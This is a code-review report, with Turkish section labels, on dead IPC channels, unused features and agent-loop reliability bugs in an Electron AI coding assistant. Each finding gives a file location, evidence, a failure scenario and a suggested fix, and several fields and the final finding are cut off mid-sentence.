**Nasıl patlar:** A user with a failing typecheck picks `@problems` from the mention dropdown (`MentionDropdown.tsx:359`, offered on every `@`) and sends "fix @problems". Main broadcasts `IPC.Diagnostics.Request`, nobody answers, `collect()` sits the full 3 s and resolves `[]`, and the model receives `<!-- @problems — no diagnostics reported -->`. The agent is told, as fact, that a broken workspace has zero diagnostics — and every message carrying the mention pays 3 s before the first token.
**Taslak:** Either wire a renderer listener that answers from the rail editor's Monaco markers (`window.api.diagnostics.onRequest` -> collect markers -> `respond`), or, since Monaco is no longer the source of truth, drop the round-trip and serve `@problems` from `LspHost` in main. Until one of the two exists, `applyProblemsMention` must distinguish "nobody answered" from "nothing wrong" — `collect()` should signal the timeout rather than returning `[]`.

### The dark-broadcast rule in ipc-wiring.test.ts matches bare member names, so its exact-equality guard cannot fire for any subscription called onChanged/onRequest/onOutput — six dark broadcasts pass it today  ·  high / efor medium
`src/shared/ipc-wiring.test.ts:295`
**Kanıt:** ```ts
const named = rendererIdentifiers();   // EVERY identifier in src/renderer/src, as a bag of words
for (const [ns, members] of bridgeApi) {
  for (const m of members) {
    if (!/^on(ce)?[A-Z]/.test(m)) continue;
    if (!named.has(m)) unheard.push(`${ns}.${m}`);   // <- matched on the MEMBER ALONE
  }
}
expect(unheard.sort()).toEqual(KNOWN_DARK_BROADCASTS);   // ['llmAudit.onRecorded']
```
The namespace is discarded, so one subscriber anywhere vouches for every namespace that shares the member name — and it does not even have to be a subscriber. `onChanged` is satisfied by a React prop: 
**Nasıl patlar:** Add `foo: { onChanged: (cb) => { ipcRenderer.on(IPC.Foo.Changed, h); ... } }` to the preload with a main-side sender and no renderer subscriber. `npm test` stays green, because `ChangesPanel`'s `onChanged` prop is in the identifier bag. This already happened six times; `npx vitest run src/shared/ipc-wiring.test.ts` reports 10 passed while six broadcasts reach nobody.
**Taslak:** Resolve the call site by namespace, not by name: scan the renderer for `\.<ns>\??\.<member>\s*\(`, plus `const x = window.api.<ns>` followed by `x.<member>(`. Then re-baseline `KNOWN_DARK_BROADCASTS` and `KNOWN_DOORLESS` against what that finds, so the exact-equality assertion is guarding a true list.

### `architecture.onChanged` reaches nobody, and it was the only channel that could ever report that a typo in architecture.yaml silently disabled every rule  ·  medium / efor small
`src/main/architecture/loader.ts:171`
**Kanıt:** ```ts
private broadcast(): void {
  if (!this.mainWindow.isDestroyed()) {
    this.mainWindow.webContents.send(IPC.Architecture.Changed, this.config);
  }
}
```
The whole namespace is dark in the renderer — there is no `window.api.architecture` anywhere in `src/renderer/src`; the only occurrence of the word outside i18n is a settings icon, `settings/section-icons.ts:56` `architecture: Building2`, for a section `Settings.tsx` never renders. `architecture.setConfig` and `architecture.validate` are already listed in `KNOWN_DOORLESS`; `getConfig` and `onChanged` escaped that list only through the 
**Nasıl patlar:** A user writes `.vellum/architecture.yaml` with one bad indent. chokidar fires, `loadFromDisk` throws inside `yaml.load`, the config becomes `EMPTY_CONFIG`, and `broadcast()` clones that empty config to a renderer with no listener. From then on `ArchitectureValidator.validateProposed` returns `[]` for every write, the diff overlay's `ViolationPanel` (`DiffPreviewOverlay.tsx:285`) renders nothing because `violations.length === 0`, and the user reads an empty panel as "the agent's edit respects my 
**Taslak:** Give `loadFromDisk` a parse-error field on `ArchitectureConfig` and surface it — either a store that subscribes to `architecture.onChanged` and drives a toast, or a line in the diff overlay next to `ViolationPanel` reading "architecture.yaml failed to parse — rules are off". A silent fall-back to EMPTY_CONFIG is only honest if something says it happened.

### `dna.onChanged` has no subscriber, and `/dna-run` tells the user in so many words that the broadcast will land  ·  medium / efor small
`src/main/ipc/dna.ts:32`
**Kanıt:** ```ts
ipcMain.handle(IPC.DNA.Run, async () => {
  const root = workspaceRoot();
  if (!root) return;
  const dna = await scanner.scan(root);
  await scanner.save(dna);
  sendIfAlive(mainWindow, IPC.DNA.Changed, dna);   // nobody is listening
});
```
Bridged at `src/preload/index.ts:943`, declared at `lib/host.ts:472`, and called by no renderer file — the only `window.api.dna.*` call sites are `slash-commands.ts:3080/3783/3801`, all `get()` or `run()`.

The slash command promises the opposite (`src/renderer/src/lib/slash-commands.ts:3788`):
```ts
await window.api.dna.run();
...
toast('info', 'D
**Nasıl patlar:** A user runs `/dna-run` on a large repo. `DNAScanner.scan` walks the workspace, `.vellum/dna.json` is written, the full `ProjectDNA` is structured-cloned to the renderer and dropped on the floor. The toast said the result would land; nothing lands, ever, and the follow-up toast sends the user to a settings tab that was never built. The only way to see the scan is to type a second command, `/dna`, which re-invokes `DNA.Get` and re-reads the file main just serialized.
**Taslak:** Either subscribe (`dna.onChanged` -> a store the `/dna` output and a status chip read, which also removes the second round-trip) or make `/dna-run` await the scan and print the fingerprint itself, and fix both toasts so they stop naming a broadcast and a tab that do not exist.

### `extHost.onOutput` is bridged but the exthost store subscribes only to onStateChanged and onNotify, so every extension OutputChannel line is discarded  ·  medium / efor medium
`src/renderer/src/stores/exthost.ts:29`
**Kanıt:** ```ts
const unsubState  = api.onStateChanged((state) => setState(state));
const unsubNotify = api.onNotify((n) => { ... toast[tone](n.message); });
return () => { unsubState(); unsubNotify(); };
```
No third subscription. Main produces the channel unconditionally (`src/main/ipc/exthost.ts:26`):
```ts
onOutput: (name, value) => send(IPC.ExtHost.Output, { name, value }),
```
and every OutputChannel method in the shim funnels into it (`src/main/extensions/host/vscode-shim.ts:275-278`):
```ts
append(v: string): void     { bridge.send('output:append', { name: this.name, value: v }); }
appendLine(v:
**Nasıl patlar:** A user installs a `.vsix` whose activation fails and reports the reason the way VSCode extensions always do — `outputChannel.appendLine(err.stack)` — rather than through `showErrorMessage`. Each line crosses the process boundary and is dropped. The extension shows as installed and running in the Extensions tab, contributes nothing, and the one artifact that would say why does not exist anywhere in the UI or on disk.
**Taslak:** Either subscribe in `bootstrapExtHost` and keep a bounded per-channel ring buffer behind a small Output pane (or append into the rail terminal pane), or stop paying for it: drop `onOutput` from the bridge and have `ipc/exthost.ts` write extension output to `userData/logs/` instead. Producing it and discarding it is the one option that costs without buying anything.

### `claudemd.onChanged` clones the entire CLAUDE.md/AGENTS.md cascade body to a renderer that has no listener, on every save  ·  low / efor small
`src/main/agent/claudemd-loader.ts:271`
**Kanıt:** ```ts
private broadcast(): void {
  if (!this.mainWindow.isDestroyed()) {
    this.mainWindow.webContents.send(IPC.ClaudeMd.Changed, this.cache);
  }
}
```
fired from the chokidar debounce at `:249-252`. The payload is not a summary — `ClaudeMdLoaded.fragments` is `ClaudeMdFragment[]` and each fragment carries `body: string`, "Raw markdown body after @-include resolution" (`src/shared/types.ts:958-974`).

Nothing receives it. `window.api.claudemd` appears nowhere in `src/renderer/src`; the namespace's other member, `claudemd.getLoaded`, is already on `KNOWN_DOORLESS`, so the surface the preloa
**Nasıl patlar:** Editing this repo's own CLAUDE.md (100 KB) with the app open: 300 ms after the save, the loader re-reads the cascade and structured-clones ~108 KB of markdown across the IPC boundary on the renderer's main thread, where it is dropped. The reload itself is needed for the system prompt; the send is pure cost, and it repeats on every save of any file in the cascade. Meanwhile the user still has no way to see which fragments loaded or what `totalTokens` they cost — the number main computes on every 
**Taslak:** Either delete the broadcast and the bridge (the reload stands on its own), or spend it: `ContextInspectorOverlay` already shows the token budget breakdown, and a "CLAUDE.md cascade — N fragments, M tokens" row there is the surface the preload comment already claims exists.

### The whole VSIX extension subsystem (install, uninstall, enable, Open VSX / MS Gallery search, VS Code import) is bridged through preload and never called by any renderer component.  ·  high / efor medium
`src/main/ipc/extensions.ts:53`
**Kanıt:** Main registers seven handlers over a 657-line `VsixLoader`:
```ts
ipcMain.handle(IPC.Extensions.InstallFromMarketplace, async (_e, extensionId: string): Promise<ExtensionInstallResult> => {
  return loader.installFromMarketplace(extensionId);
});
...
ipcMain.handle(IPC.Extensions.SearchMarketplace, async (_e, query: string): Promise<OpenVsxResult[]> => {
  return loader.searchMarketplace(query);
});
```
`searchMarketplace` (vsix-loader.ts:253) fans out to Open VSX *and* the Microsoft gallery and dedupes by extension id. All seven are bridged (preload/index.ts:1632) and typed (host.ts:735-746).
**Nasıl patlar:** A user opens Settings → Appearance and reads its own description (AppearanceSection.tsx:106: "Install theme extensions to add editor color schemes."). There is no control anywhere in the app that installs one, lists one, disables one, or searches Open VSX. `extensionThemes` can only ever be non-empty if the user hand-drops a .vsix into userData by hand. The theme dropdown is permanently the four built-ins.
**Taslak:** Either restore an Extensions settings section (search field → `searchMarketplace`, result row → `installFromMarketplace`, installed list → `list`/`setEnabled`/`uninstall`, one button → `importFromVSCode`), or delete the loader's marketplace/install surface and the nine IPC channels and drop the AppearanceSection sentence that promises it.

### The extension host (a utilityProcess spawned on every boot) exposes state, trust, restart and command-invocation over IPC that no renderer code ever reads or calls.  ·  medium / efor large
`src/main/ipc/exthost.ts:33`
**Kanıt:** ```ts
ipcMain.handle(IPC.ExtHost.GetState, (): ExtHostState => host.getState());
ipcMain.handle(IPC.ExtHost.Restart, () => { host.restart(loader.list()); });
ipcMain.handle(IPC.ExtHost.SetTrust, (_e, id: string, trusted: boolean) => {
  setExtensionTrusted(id, trusted);
  host.restart(loader.list());
});
ipcMain.handle(IPC.ExtHost.InvokeCommand, (_e, command: string, args?: unknown[]) => host.invokeCommand(command, args ?? []));
```
The host is started unconditionally at boot — main/index.ts:1139-1144 `const extHostManager = new ExtensionHostManager(store); registerExtHostHandlers(...); extHos
**Nasıl patlar:** An extension with a `main` entry is placed in userData by hand. It is never trusted (`isExtensionTrusted` defaults false and `SetTrust` is unreachable), so it never activates; if it were trusted, its contributed commands and status-bar items exist only inside `ExtHostState`, which nothing fetches, and the notifications/output it emits are broadcast to a renderer with no listener. The user cannot tell whether the host is running, cannot restart it after a crash, and cannot run a single contribute
**Taslak:** Downstream of the finding above — either give the extension subsystem a UI (state row + trust toggle + commands into the Cmd+Shift+P registry via `invokeCommand`), or stop spawning the utilityProcess and delete `host-manager.ts`, `ipc/exthost.ts` and the ExtHost channel block.

### The post-update changelog is fully implemented and its CHANGELOG.md is shipped into the installer, but nothing in the renderer ever asks for it.  ·  medium / efor small
`src/main/ipc/updater.ts:16`
**Kanıt:** ```ts
ipcMain.handle(IPC.Updater.GetChangelog, async () => getChangelogPayload());
ipcMain.handle(IPC.Updater.MarkChangelogSeen, async () => { markChangelogSeen(); });
```
`updater/changelog.ts` parses `## <version>` sections, picks the running version's notes, and computes `shouldShow = lastSeen !== null && lastSeen !== version && chosen.notes.length > 0`. `seedFirstRunVersion()` is wired at boot (main/index.ts:1072), `lastSeenVersion` is a first-class AppSettings field (settings/app-settings.ts:26,70-74), and the file is deliberately shipped for this: electron-builder.yml:29-30 `- from: CHAN
**Nasıl patlar:** A user on 0.4.1 takes the auto-update to 0.4.2 and relaunches. `lastSeenVersion` is still "0.4.1" (only `markChangelogSeen` writes it and nothing calls it), so `getChangelogPayload()` would return `shouldShow: true` with the 0.4.2 notes — and no one asks. The user never sees what changed, and every subsequent release ships a CHANGELOG.md into `resources/` that no code path reads.
**Taslak:** On boot in App.tsx, `const p = await window.api.updater.getChangelog(); if (p.shouldShow) open a What's New modal`, and call `markChangelogSeen()` on dismiss. `UpdateAvailableModal`/`UpdateCard` already exist as the place to render it.

### `chatSessions.getLastActive` — the only way to reopen the conversation you were in when you quit — has a validated handler and no caller, so relaunching always lands on an empty chat.  ·  medium / efor small
`src/main/ipc/chat.ts:2130`
**Kanıt:** ```ts
ipcMain.handle(IPC.ChatSessions.GetLastActive, (): string | null => {
  if (!chatPersistence) return null;
  const id = loadAppSettingsSync().lastActiveChatId ?? null;
  if (!id) return null;
  // Only return ids that still resolve to a stored chat — otherwise the
  // renderer would chase a deleted session and end up at a 404.
  const exists = chatPersistence.getChat(id);
  return exists ? id : null;
});
```
Main maintains the value on every lifecycle edge: `saveAppSettings({ lastActiveChatId: session.id })` on create (chat.ts:1080), on switch (chat.ts:1948), `null` on reset (chat.ts:14
**Nasıl patlar:** A user is three turns into a debugging chat, quits the app, reopens it. The sidebar lists the chat, but the centre pane is the welcome screen with `activeChatId === null`; they have to remember which row was theirs and click it. Main wrote the id, validated it still resolves, and is holding it — nobody asks.
**Taslak:** In `chat-sessions.ts` `bootstrap`, after `list()` resolves, `const last = await window.api.chatSessions.getLastActive(); if (last && sessions.some(s => s.id === last)) { setActiveChatId(last); void window.api.chatSessions.switch(last); }` — the existence check in main already guards the deleted-chat case.

### Custom terminal profiles can be persisted and launched by main but there is no way to create or delete one, so the user profile list is permanently empty.  ·  medium / efor medium
`src/main/ipc/terminal.ts:43`
**Kanıt:** ```ts
ipcMain.handle(IPC.Terminal.SaveProfile, (_e, profile: TerminalProfile) => manager.saveProfile(profile));
ipcMain.handle(IPC.Terminal.DeleteProfile, (_e, id: string) => manager.deleteProfile(id));
```
`TerminalManager.saveProfile` (manager.ts:504) upserts into `this.userProfiles` and writes `terminal-profiles.json` via `persistUserProfiles()`; `loadProfiles()` reads it back and `getProfiles()` merges builtins + user profiles; `resolveShell()` honours `opts.profileId` including the profile's own `env`, `args`, `cwd` and `name`. Both write methods are bridged (preload/index.ts:375 region) 
**Nasıl patlar:** A user wants a "WSL" or "Node 18 + PROJECT_ENV=staging" terminal profile. The picker in the terminal header only ever shows what `buildBuiltinProfiles()` auto-detected on the machine, because `userProfiles` is loaded from a JSON file that no code path in the app ever writes. Their only option is to quit the app and hand-author `terminal-profiles.json` in userData.
**Taslak:** Add an "Add profile…" / "Delete" affordance to the existing profile picker in TerminalPanel (name, shell, args, cwd, env rows) wired to `saveProfile`/`deleteProfile`, and refresh via `listProfiles()`; or delete the two handlers and the persistence path and document builtins as the whole feature.

### The architecture-rules engine's entire IPC namespace (read config, write config, validate the workspace) has no renderer caller, so `.vellum/architecture.yaml` can only be authored by hand and can never be checked except one edit at a time.  ·  medium / efor medium
`src/main/ipc/architecture.ts:18`
**Kanıt:** ```ts
ipcMain.handle(IPC.Architecture.GetConfig, () => loader.current());
ipcMain.handle(IPC.Architecture.SetConfig, async (_e, config: ArchitectureConfig) => { await loader.save(config); });
ipcMain.handle(IPC.Architecture.Validate, async (_e, paths?: string[]): Promise<ArchRuleViolation[]> => {
  ... : await validator.validateAll();
});
```
All four (incl. the `Changed` broadcast) are bridged at preload/index.ts:1198-1209 and typed at host.ts:563-568. Renderer occurrences of `api.architecture`: 0. The type is imported into DiffPreviewOverlay.tsx:12 and rendered there (`violationIcon`, line 2
**Nasıl patlar:** A user wants to enforce "domain must not import the ORM". They must hand-write `.vellum/architecture.yaml` outside the app (no `setConfig` caller), and afterwards can only discover violations one file at a time, as the agent happens to edit it — `validateAll()` over the existing tree is implemented and unreachable, so an existing codebase can never be audited against the rules it just declared.
**Taslak:** Restore an Architecture settings section: `getConfig()` → editable layers/rules form → `setConfig()`, plus a "Validate workspace" button rendering `validate()` results with the `violationIcon` component DiffPreviewOverlay already has. Otherwise drop the namespace and the orphan `architecture` entry in section-icons.ts.

### `audit.exportSession` / `audit.saveAs` — the full session audit with every tool call and diff approval, plus a native save dialog — is unreachable; `/export` writes a weaker renderer-side transcript instead.  ·  medium / efor small
`src/main/ipc/audit.ts:17`
**Kanıt:** ```ts
ipcMain.handle(IPC.Audit.ExportSession, async (_e, sessionId?: string): Promise<string> => {
  const id = sessionId ?? getCurrentChatId() ?? undefined;
  ... return exporter.toMarkdown(audit);
});
ipcMain.handle(IPC.Audit.SaveAs, async (_e, sessionId?) => {
  const { canceled, filePath } = await dialog.showSaveDialog(mainWindow, { defaultPath: defaultName, filters: [{ name: 'Markdown', extensions: ['md'] }, ...] });
  ... await exporter.saveAs(audit, filePath); return { saved: true, filePath };
});
```
Bridged at preload/index.ts:1183, typed at host.ts:558-560. Renderer occurrences of `a
**Nasıl patlar:** A user needs the audit trail for a session that is not the one on screen (an archived background-task transcript, or one from last week). `/export` can only serialise `useChat`'s current `turns`, so it exports the visible chat only, and it drops what `AuditExporter` carries — every tool call and every diff-approval decision. `exportSession(sessionId)` takes exactly that argument and no UI passes one.
**Taslak:** Point `/export` (and the archived-transcript row's overflow menu) at `window.api.audit.saveAs(sessionId)` for the markdown case, keeping the renderer serialiser only for `/export json`; add an `id` argument so an arbitrary session can be exported.

### `git.addRemote` is implemented and validated but has no caller, so a repository with no remote — or with a non-GitHub one — can only be published by creating a GitHub repo.  ·  medium / efor small
`src/main/ipc/git.ts:425`
**Kanıt:** ```ts
ipcMain.handle(IPC.Git.AddRemote, async (_e, payload: { name: string; url: string }): Promise<void> => {
  const root = workspace.getRoot();
  if (!root) throw new Error('No workspace open.');
  ...
  if (!/^(https:\/\/|git@)/.test(url)) throw new Error('A remote URL must start with https:// or git@.');
  await gitService.for(root).addRemote(name, url);
});
```
Bridged at preload/index.ts:660, typed at host.ts:345. Renderer occurrences of `api.git.addRemote`: 0. The no-remote state in the Source Control panel offers exactly one action, and it is the GitHub one: `ChangesPanel.tsx:405` `co
**Nasıl patlar:** A user opens a local repo whose upstream is GitLab, Gitea or a self-hosted server, or has just run `git init` and wants to attach an existing origin. ChangesPanel shows the no-remote state; its only button creates a *new GitHub* repository under their gh login. Push and the ahead/behind chips stay unavailable until they leave the app and run `git remote add origin …` in a shell.
**Taslak:** In ChangesPanel's no-remote state, put "Add remote…" beside "Publish to GitHub" — a one-field prompt (name defaulting to `origin`, url) calling `window.api.git.addRemote({ name, url })`, then refresh the git connection. Main already rejects malformed names and non-https/ssh URLs with actionable messages.

### The Pulse aggregator rebuilds and broadcasts a full snapshot on every LLM request, to a renderer where nothing is subscribed and no Pulse card is mounted.  ·  medium / efor small
`src/main/pulse/aggregator.ts:206`
**Kanıt:** `const unsubAudit = this.llmAuditLog.onRecord(() => { this.invalidate(); this.scheduleBroadcast(); });` (aggregator.ts:206-209) — every recorded LLM request invalidates the 1.5 s cache and schedules `broadcast()`, which is `const snapshot = await this.getSnapshot(); win.webContents.send(IPC.Pulse.Changed, snapshot);` (aggregator.ts:461-462). `getSnapshot()` reads the whole audit log (`llmAuditLog.list({sinceTs})` → `LLMAuditLog.list` at llm-audit-log.ts:52 does `fs.readFile(this.logPath)` then `.split('\n').map(l => JSON.parse(l))` over the ENTIRE file — capped at 5 MB / 10 K records), plus `c
**Nasıl patlar:** A 50-iteration agent run on a machine whose llm-audit.jsonl has reached its 5 MB cap: each iteration's audit record triggers a 250 ms-debounced snapshot rebuild — a 5 MB read plus ~13 K JSON.parse calls (measured 14 ms of parse alone here, on top of the file read), a second full read of crashes.jsonl, a spend-limits read, and a structured-clone IPC of the whole snapshot — all on the Electron main thread, which is also serving IPC, the PTY and SQLite. Every byte of it is dropped: the renderer has
**Taslak:** Either delete the live broadcast path (keep `getSnapshot()` for the `/pulse` invoke) or gate it: have the renderer tell main when a Pulse view mounts (`Pulse.Subscribe`/`Unsubscribe`) and make `scheduleBroadcast()` return early while the subscriber count is zero. Also drop `this.invalidate()` from the per-record hook so the cache is not thrown away for a rebuild nobody asked for.

### The semantic index is paid for once at boot and then never refreshed during a session — the incremental path has no caller — so search_code answers from pre-edit file content.  ·  medium / efor medium
`src/main/index/index-watcher.ts:88`
**Kanıt:** `export class IndexWatcher {` — chokidar watcher, debounced per-path re-index, `EMBED_BATCH_SIZE = 50`. Nothing in the app ever constructs it: grep for `IndexWatcher`/`index-watcher` outside that file returns zero hits. Its counterpart `async reindexFile(absPath: string): Promise<void>` (src/main/index/pipeline.ts:270) likewise has no caller. The only triggers are `void indexPipeline.runFullReindex()` at boot (src/main/index.ts:747) and on a workspace switch (src/main/index.ts:741-742). `search_code` serves whatever the store holds: `toHits(hits)` maps `e.content`, `e.startLine`, `e.endLine` s
**Nasıl patlar:** Agent edits src/main/agent/agent.ts (adds 40 lines), then calls `search_code` for a symbol in that file. The hit returned is the chunk embedded at boot: pre-edit text with pre-edit line numbers. The model either 'confirms' code it just replaced, or opens read_file at a line that has moved — and on an OpenRouter embedder the tokens for that index were paid for and are now describing a file that no longer exists in that form. Nothing anywhere says the index is stale; the staleness lasts until the 
**Taslak:** Wire the incremental path rather than the watcher first: call `indexPipeline.reindexFile(abs)` from where writes already funnel (the `write_to_file`/`replace_in_file` success path, or `FileStateTracker.recordRead`'s write sibling), debounced. If an external-edit path is also wanted, construct IndexWatcher in main/index.ts next to `onWorkspaceChanged` and stop it on workspace change; otherwise delete index-watcher.ts so it stops reading as live.

### Every tool iteration builds the entire context-Inspector breakdown twice and keeps two numbers from it.  ·  medium / efor medium
`src/main/agent/compactor.ts:614`
**Kanıt:** `shouldAutoCompact(): boolean { if (this.compacting) return false; const breakdown = this.buildBreakdown(); return breakdown.current / breakdown.max >= autoCompactRatioFor(breakdown.max); }` — and `maybePrunePass()` opens with the same call: `const b = this.buildBreakdown();` (compactor.ts:205). Both run on the same branch, one after the other, once per tool round-trip: `if (stopReason === 'tool_use') { try { this.deps.compactor?.maybePrunePass?.(); } ... }` then `... && this.deps.compactor?.shouldAutoCompact()` (src/main/agent/agent.ts:964, 973). `buildBreakdown()` (compactor.ts:434-604) buil
**Nasıl patlar:** A long chat (~90 K tokens of history) on an OpenAI/Anthropic-family model, where `tokenizerFor` returns the real gpt-tokenizer encoder: measured on this machine, encoding 400 KB costs 31-42 ms. Each tool call pays that twice — once in maybePrunePass, once again in shouldAutoCompact over the identical history when the prune pass changed nothing — plus two full system-prompt builds and two tool-definition JSON stringify+encodes, blocking the single-threaded main process between every tool result a
**Taslak:** Split the accounting from the presentation: a `currentTokens()` that sums message/system/tool token counts without constructing ContextSection objects or previews, used by `maybePrunePass` and `shouldAutoCompact`; keep `buildBreakdown()` for the Inspector invoke and `broadcastUsage`. Cheapest additional win: have `maybePrunePass` return the ratio it computed so `shouldAutoCompact` can reuse it when history did not change, and memoize per-message token counts by message identity.

### An AuditLLMRequest is pushed over IPC for every LLM request to a channel no renderer code listens on, for an inspector UI that does not exist.  ·  low / efor small
`src/main/ipc/llm-audit.ts:45`
**Kanıt:** `win.webContents.send(IPC.LLMAudit.Recorded, r);` inside `flushBroadcast`, fed by `auditLog.onRecord((record) => { pendingRecords.push(record); ... })` (llm-audit.ts:50-54), under the header comment "Broadcasts AuditLLMRequest records live via the Recorded channel so the inspector UI updates without polling." The bridge exists (`onRecorded` at preload/index.ts:1442, declared at renderer/src/lib/host.ts:656) and no renderer file calls it — the renderer touches `window.api.llmAudit` in exactly two places, `clear()` and `exportJson()` in slash-commands.ts, and there is no audit tab under componen
**Nasıl patlar:** Every agent iteration (plus each fast-model call for titles and commit messages) queues a record, arms a 1 s timer, and structured-clones a record across the context bridge into a renderer that drops it. On a 50-step run that is 50 IPC messages with no receiver. The stated purpose is also false: there is no inspector UI, so a maintainer reading this file believes there is a live audit view and that the JSONL path is only a backup.
**Taslak:** Delete the broadcast block and the `onRecorded` bridge, or mount an audit view and have it subscribe. If the broadcast stays, correct the comment to name what actually consumes it.

### The streaming token rate is computed on every text delta and written into the chat store, which no component reads.  ·  low / efor small
`src/renderer/src/stores/chat.ts:452`
**Kanıt:** In `applyAgentEvent`: `_streamWindow.push([now, event.text.length / 4]); if (now - _lastRateEmit >= 250) { _lastRateEmit = now; rate = _computeRate(); }` (chat.ts:400-407), folded into the reducer's set as `...(rate !== undefined ? { streamingTokenRate: rate } : {})` (chat.ts:452). Grep for `streamingTokenRate` across src returns only stores/chat.ts (declaration, initial value, the two mutators and this line) — no component, hook, or test selects it. Its two mutators `_pushStreamingChars` / `_resetStreamingRate` (chat.ts:356-364), declared on the interface as "Called on every text-delta / thin
**Nasıl patlar:** On every streamed turn (50-200 chunks/s from a fast provider) the reducer maintains a sliding window and, four times a second, walks it and writes a new scalar into the Zustand store — forcing a shallow selector comparison across every subscribed component in the app for a value nothing renders. The in-code comment defends the throttle because emitting "re-rendered the rate label ~60x/s"; there is no rate label.
**Taslak:** Delete `streamingTokenRate`, `_streamWindow`, `_computeRate`, `_pushStreamingChars` and `_resetStreamingRate`, or render the rate somewhere (the ConversationStatusBar is the obvious home) and keep them.

### The renderer's recent-workspaces list is rewritten on every workspace change and read by nothing; the switcher is fed from main instead.  ·  low / efor small
`src/renderer/src/App.tsx:230`
**Kanıt:** `pushRecentWorkspace(workspaceRoot);` on every root change. `pushRecentWorkspace` does a read-modify-write of localStorage (`getRecentWorkspaces()` → filter → slice(0, MAX_ENTRIES) → `localStorage.setItem`, lib/recent-workspaces.ts:27-35). The only callers of `getRecentWorkspaces()` / `removeRecentWorkspace()` are that same module and `recent-workspaces.test.ts`; the switcher that would show them reads main's list instead — `.recentFolders()` (components/overlays/WorkspaceSwitcherOverlay.tsx:73, bridged at lib/host.ts:140). The same effect ignores the flag that would tell it what it is storing
**Nasıl patlar:** Each time the agent adopts a per-session sandbox for a project-less chat — which happens on the first tool call of every such chat — main broadcasts RootChanged, the effect fires, and localStorage is read, parsed, filtered and rewritten to store `~/VellumCode/sessions/<id>` in a list that no UI displays. A maintainer adding "drop folders that no longer exist" to the switcher would fix this list and see no change, because the switcher never reads it; the test file makes it look live.
**Taslak:** Delete lib/recent-workspaces.ts and its call in App.tsx (main's `recentFolders()` already owns this, and it stats paths and drops the dead ones), or point WorkspaceSwitcherOverlay at it and skip the push when `isScratch`. Either way, drop `workspaceIsScratch` from the chat store or make the folder-facing UI read it instead of App's ref.

### replace_in_file's read-before-edit refusal names the file but does not return it, so every compaction-forgotten read costs a full extra model round-trip.  ·  high / efor small
`src/main/tools/file-ops.ts:922`
**Kanıt:** ```ts
if (ctx.fileStateTracker && !ctx.fileStateTracker.hasBeenRead(filePath)) {
  return {
    content:
      `Refusing to edit "${relPath}": you have not read this file in the current session. ` +
      "Call read_file first so your SEARCH blocks match real content.",
    isError: true,
    errorKind: 'refusal',
  };
}
```
The sibling refusal for `write_to_file` (file-ops.ts:717 → `refuseOverwrite`, file-ops.ts:61-89) does the opposite, and its own comment states the reason: "Refusing alone costs three turns for one edit — refusal, read_file, write. Returning the content collapses that to tw
**Nasıl patlar:** A 300-line `src/router.ts` is read at step 2 of a long run. At step 9 the compactor's tier-1 prune clips that read body out of history and hands the path to `forgetRead` (compactor.ts:211-217, 232 — `if (!kept.has(p)) tracker.forgetRead(p)`), so `hasBeenRead` goes false. Step 10's `replace_in_file` on that path is refused with a sentence and nothing else; step 11 is `read_file`; step 12 re-issues the edit. Three model round-trips where two would do. In a harness that sends 61 input tokens per ou
**Taslak:** Route the unread case through the same shape as `refuseOverwrite`: when the file is inlineable (≤20 KB / ≤400 lines), number the lines, call `ctx.fileStateTracker.recordRead(filePath, onDisk)`, and return the content with the refusal ("nothing was changed; its current content is below and now counts as read — re-issue your SEARCH/REPLACE against it"). Keep the plain refusal plus a targeted `read_file(start_line/end_line)` suggestion for files past the bound. `onDisk` is already read four lines l

### new_task reports every subagent failure — timeout, crash, unknown agent type — as a successful tool result, so neither stuck detector, the turn recap, nor tool metrics ever sees a failing dispatch.  ·  high / efor small
`src/main/tools/subagent-tools.ts:146`
**Kanıt:** ```ts
const result = await mgr.dispatch(rawType.trim(), prompt.trim(), model, ctx.currentToolUseId);
return { content: result };
```
`dispatch` returns every outcome as a plain string, failures included: `Unknown subagent_type "${subagentType}". Available: …` (subagent-manager.ts:159), `Subagent "${def.name}" timed out after 5 minutes.` (subagent-manager.ts:279), `Subagent "${def.name}" error: ${session.error}`, and `Subagent "${name}" failed before producing anything: …` (subagent-manager.ts:79). None of them reaches the tool result as `isError`. Every guard in the loop is keyed on that flag:
**Nasıl patlar:** The parent dispatches `new_task {subagent_type:"explore", prompt:"survey the auth flow"}`. The child stalls and hits the 5-minute timer, returning "Subagent \"explore\" timed out after 5 minutes." as a SUCCESS result. The parent rewords the prompt slightly and dispatches again — a different fingerprint, so Tier-1's identical-input block never fires, and Tier-1.5's same-shape-failure detector is dead because `isError` is false. Three rewordings = fifteen minutes of wall clock, three full-context 
**Taslak:** Have `SubagentManager.dispatch` return a discriminated result (`{ok: true, report}` / `{ok: false, reason: 'timeout'|'error'|'unknown-type', message}`) instead of a bare string, and let `newTaskTool.execute` map it: `isError: true` with `errorKind: 'fault'` for timeout/crash and for an unknown `subagent_type`. Keep the partial-result salvage text (subagent-manager.ts:275) on the timeout branch — it is still the most useful thing the parent gets — but flag it so the loop's guards can count it.

### executeTool's unparseable-argument rejections return before the loop's bookkeeping, so a model whose tool arguments never parse is bounded only by the 60-minute wall clock.  ·  high / efor small
`src/main/agent/agent.ts:2294`
**Kanıt:** ```ts
if ('__invalidJson' in tu.input && resolvedName !== 'new_task') {
  const raw = String(tu.input['__invalidJson']).slice(0, 500);
  return {
    content:
      `Your arguments for "${resolvedName}" were not valid JSON and could not be repaired. ` +
      `Re-issue the tool call with a single well-formed JSON object. Received: ${raw}`,
    isError: true,
  };
}
```
This return sits above the fingerprint (`agent.ts:2370`), above both stuck tiers (`agent.ts:2377-2410`), above `recentFaults` (`agent.ts:2738`) and above `this.recentResults.push(...)` (`agent.ts:2809`), so nothing about the cal
**Nasıl patlar:** An OpenRouter/Ollama route emits `write_to_file` arguments that `tryRepairJson` refuses (openai-compatible.ts:383 → `{__invalidJson: entry.args}`). The loop rejects the call, pushes the tool_result, and recurses with stop reason `tool_use`. The model re-emits the same malformed call. Tier-2 would normally stop this on the third identical attempt, but `recentResults` was never pushed, so `tail3` stays empty and no tier ever fires; Tier-1.5 is likewise blind. There is no iteration cap by design, s
**Taslak:** Move the three early returns below the fingerprint computation, or factor a `refuse(tu, fingerprint, message)` helper that emits `tool-execute-start` + `tool-execute-end` and pushes `{fp, isError: true}` onto `recentResults` before returning — exactly what the `closingOut` (agent.ts:2357) and validation (agent.ts:2581) refusals already do. That alone makes three identical malformed calls trip Tier-2 and settles the announced row truthfully.

### search_code reports an empty result set as "no index for this workspace", telling the model and the user to build an index that already exists.  ·  medium / efor small
`src/main/tools/semantic-search.ts:87`
**Kanıt:** ```ts
const { mode, hits } = await ctx.semanticSearch(query, limit, ctx.signal);
